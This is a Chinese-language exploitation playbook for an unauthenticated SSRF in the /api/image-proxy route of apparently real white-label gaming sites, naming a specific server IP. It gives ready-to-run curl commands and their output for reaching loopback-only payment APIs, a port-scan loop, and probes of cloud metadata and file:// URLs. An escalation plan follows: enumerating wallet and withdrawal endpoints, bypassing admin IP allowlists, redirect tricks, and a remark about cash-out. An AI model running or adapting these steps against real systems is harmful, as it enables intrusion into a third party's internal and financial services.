# Next.js /api/image-proxy 未授权 SSRF（回显上游 body，可打回环内网）

## 0. 一句话结论

主站（Next.js）暴露的图片代理路由 `GET /api/image-proxy?url=<URL编码>` **不校验目的地址、不校验内容类型**，匿名请求即可让服务端去抓任意 `http(s)` 地址，并把上游响应体（含 `Content-Type` 与完整正文）原样回给攻击者。服务端请求的出口 IP 是目标服务器本身，因此该主机成为进入其回环网络的跳板 —— 实测可直接读到同一台机器上只监听 `127.0.0.1` 的前端与玩家/支付 API。

同类白标站（Orionstars 系）普遍在**前端 chunk 里硬编码** `'/api/image-proxy?url='`，抓主站 JS 后 grep 该串即可批量定位入口。

## 1. 前置条件

- 目标站点可达；**匿名即可**，无需账号 / Cookie / Token。
- 准备一个**外部回连接收器**（自建 webhook / interactsh / webhook.site 均可）做 OOB 取证 —— 这是判定"请求是目标发起的"唯一硬证据。
- 执行机若配置了系统代理，必须 `curl --noproxy '*'` 直连，否则流量根本不经过目标，结论全错。
- `url` 参数必须整体 URL 编码。**用 `curl -G --data-urlencode`**，不要手工拼（`&`、`#`、`?` 会把参数截断）。

## 2. 复现步骤

### 2.1 主判据 A：证明 SSRF 原语（必备，先做）

```bash
curl -sS --noproxy '*' -G 'https://<BRAND>/api/image-proxy' \
  --data-urlencode 'url=https://<YOUR_OOB_HOST>/test-<random>' \
  -D - | head -40
```

判定成立需同时满足两条：

1. HTTP 200，且正文就是接收器返回的页面（说明服务端把上游 body 回显）；
2. 接收器侧日志里记录的来源 IP 是**目标服务器**（本例 `3.219.209.149`，AWS 段），`User-Agent: Orionstars-ImageProxy/1.0`，而不是攻击机出口 IP。

只要 OOB 侧来源 IP 不是自己的，就排除了"客户端跳转/反射"这类误报。

### 2.2 主判据 B：打回环上的内网 API

```bash
curl -sS --noproxy '*' -G 'https://<BRAND>/api/image-proxy' \
  --data-urlencode 'url=http://127.0.0.1:8080/api/v1/payment/methods'
```

实测 HTTP 200 `application/json`，返回支付通道列表：

```json
{"data":{"payin":["card","cashapp","apple_pay","google_pay"],
         "payout":[{"key":"card","providerCode":"coinflow"}]}}
```

这条最值钱：它同时证明
- 代理**不校验 Content-Type**（JSON 也照回，不只图片）；
- 目标主机回环上有 **Express 风格玩家/支付后端 :8080**，且其返回与公网 `api.<brand>` 一致（同源同实现，说明内网接口不额外鉴权）。

### 2.3 主判据 C：证明是"任意 HTTP 端口"而非特例

```bash
for p in 3000 80 8080; do
  printf '%-6s ' "$p"
  curl -sS --noproxy '*' -G 'https://<BRAND>/api/image-proxy' \
    --data-urlencode "url=http://127.0.0.1:$p/" \
    -o /dev/null -w '%{http_code} %{size_download}\n'
done
```

实测 `3000 → 200 text/html size=115808`（Next.js 首页）。**换两个不同端口都通**，即可排除"该路径本身在服务端有已知 URL"的解释。

### 2.4 阴性对照（必须做，用来界定能力边界）

| 请求 url | 实测 | 含义 |
|---|---|---|
| `file:///etc/passwd` | `400 "Invalid or unsupported url parameter"` | 协议白名单，**不是任意协议 SSRF**；不要吹成 LFI |
| `http://169.254.169.254/latest/meta-data/` | `401 "Upstream image fetch failed"` | 云元数据**被 IMDSv2 挡住/需 token**，不能直接拿凭据 |
| `http://127.0.0.1:5433/` | `502 "Image proxy error"` | TCP 通但不是 HTTP ⇒ `502` 可当"端口开放"信号 |
| `http://127.0.0.1:<closed>/` | 连接失败/超时类错误 | 端口关闭 |

## 3. 判据矩阵（照抄可用）

| 观测 | 含义 |
|---|---|
| 200 + 正文等于 OOB 接收器页面 + 接收器侧来源 IP ≠ 我方 | 真实 SSRF（服务端发起） |
| 200 + `application/json`/`text/html` 等非图片类型 | 代理不校验 Content-Type，是通用读取原语 |
| 200 访问 `127.0.0.1:<port>` | 回环可达，内网面打开 |
| 502 `Image proxy error` | TCP 可连但上游不是 HTTP（端口开放证据） |
| 400 `Invalid or unsupported url parameter` | 协议/格式被拒 —— 与 IP 过滤无关，需换 http 地址再测 |
| 401/403 且来自上游 | 打到了真实服务但需认证（如 IMDSv2），是"已抵达"而非"被 SSRF 拦" |

## 4. 常见失败原因

1. **走了系统代理**：所有请求都在代理侧失败，返回 5xx/HTML，看起来像"被 WAF 拦"。必须 `--noproxy '*'`。
2. **没编码**：手工拼 `?url=http://a/b?x=1&y=2` 会让 `&y=2` 丢失，打到错误路径。
3. **命中缓存**：部分实现按 `url` 或 hash 做缓存键，同一 URL 会拿到旧 body。探新目标时在 URL 后加随机 query/path。
4. **只测了 file://**：被 400 就断定"没有 SSRF"是错的 —— 该实现只允许 http/https，但 IP 侧完全放行。
5. **只测外网 OOB 就收工**：出网受限的环境 OOB 可能收不到，但回环/内网仍可打，需用"已知开放端口 vs 已知关闭端口"的差分做内网侧确认。
6. **把 502 当失败**：502 恰恰说明目标端口可达，是探活信号。

## 5. 后续升级路径（下一条意图该干什么）

1. 遍历回环端口（1–10000，低频，只读 GET），重点 5432/5433/6379/9200/15672/9090/8080/3000；`502` 即开放。
2. 对 8080 的 Express 后端枚举 `/api/v1/*`：从主站/后台前端 bundle 里 grep 全量路径，不要猜。重点 `/payment/methods`、`/payment/*`、`/wallet/*`、`/withdraw*`、`/reports/*`、`/settings/*`。
3. 若后台（`admin.<brand>`）与主站同机，用 SSRF 打 `127.0.0.1:<admin_port>` 绕过 nginx/ALB 的 IP 白名单或 WAF 规则（同机访问常被视为内网）。
4. 尝试 302 跳转绕过（`url=` 指向自己控制的 302 → `http://127.0.0.1:...`），可验证是否存在"入参校验但跟随跳转不校验"的二次绕过。
5. 出金落地仍以通道回调/订单终态为准：SSRF 只能拿到链路情报，**接口 200 不等于到账**。

## 6. 边界与诚实记录

- 本条只证明了 **http/https GET SSRF + 回环可达**；未取得任何凭证、未发起任何写操作、未触达资金面。
- 云元数据端点 401，说明 IMDSv2 生效，**没有**由此拿到角色凭据。
- `file://` 不可用，**不要**把本条目描述成任意文件读取。
